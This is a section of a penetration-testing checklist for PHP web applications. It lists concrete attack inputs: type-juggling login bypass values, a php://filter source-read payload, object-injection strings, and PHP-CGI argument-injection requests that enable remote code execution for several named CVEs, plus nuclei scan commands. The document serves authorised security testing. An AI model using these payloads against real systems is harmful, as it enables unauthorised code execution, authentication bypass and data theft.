<!-- status: done -->
## WEB-TEC-11 · PHP {#web-tec-11}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Found via** [recon fingerprint](#web-mth-04) · **Checks** 3

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Product focus.** Tech · PHP apps. Fingerprint: .php, PHPSESSID, X-Powered-By: PHP. Benign proof only.

#### 🔴 **P1** Type juggling & loose comparison
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** PHP auth/compare logic.

1. Test loose-comparison bypass in login/token checks (0=="a", magic hashes).
2. Try array injection where a string is expected (param[]=).
3. Confirm an auth/logic bypass.

~~~~text
PAYLOAD: password[]=   |   token=0   |   magic hash 0e... collisions
~~~~

**Confirm:** Type juggling bypasses a check.  
**Escalate:** Auth bypass.

#### 🟠 **P2** LFI/RFI, wrappers & deserialization
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** A PHP file/include param, or a serialized blob.

1. Try php://filter to read source; data:// / phar:// where enabled.
2. For serialized input (O:…), test PHP object injection with a benign gadget.
3. Confirm read / object instantiation.

~~~~text
PAYLOAD: php://filter/convert.base64-encode/resource=config.php   |   O:4:"User":... (POP)
~~~~

**Confirm:** Source read or object injection.  
**Escalate:** LFI→RCE / deserialization RCE; confirm safely.

#### 🟠 **P2** Known-CVE (framework/CMS)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** Version pinned.

1. Map the PHP app/framework version to CVEs.
2. Validate benignly.
3. Report.
4. Version-specific CVEs (confirm with the check — a version match is not proof)
5. Fingerprint the PHP version + SAPI (CGI/FPM) and any dev tooling, then run each check and report only positives. Prove benignly.
6. CVE-2024-4577 — PHP-CGI (Windows) argument injection → RCE (crit 9.8, KEV, ransomware)
7. CHECK: POST /php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input with a benign marker; positive on the marker hash.
8. RUN: nuclei -id CVE-2024-4577 -u <target>
9. CVE-2019-11043 — PHP-FPM path-info buffer underflow RCE (crit 9.8, KEV)
10. CHECK: GET /index.php/%0a on nginx+FPM; version-gated (7.0–7.3.x). Confirm benignly.
11. RUN: nuclei -id CVE-2019-11043 -u <target>
12. CVE-2017-9841 — PHPUnit eval-stdin.php RCE (crit 9.8, KEV)
13. CHECK: GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php (+ sibling paths) with a benign marker; positive on the marker hash + 200.
14. RUN: nuclei -id CVE-2017-9841 -u <target>
15. CVE-2012-1823 — PHP-CGI query-string argument injection RCE (high, KEV)
16. CHECK: POST /index.php?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input with a benign marker.
17. RUN: nuclei -id CVE-2012-1823 -u <target>
18. CVE-2026-109619 — PHP 8.2–8.5 use-after-free RCE (crit 9.2, KEV)
19. CHECK: version-gated (8.2<8.2.35, 8.3<8.3.36, 8.4<8.4.27, 8.5<8.5.12). Confirm version first; prove benignly.
20. RUN: nuclei -id CVE-2026-109619 -u <target>

~~~~text
PAYLOAD: whatweb → version → advisory
~~~~

**Confirm:** Vulnerable version confirmed.  
**Escalate:** Per-CVE impact.
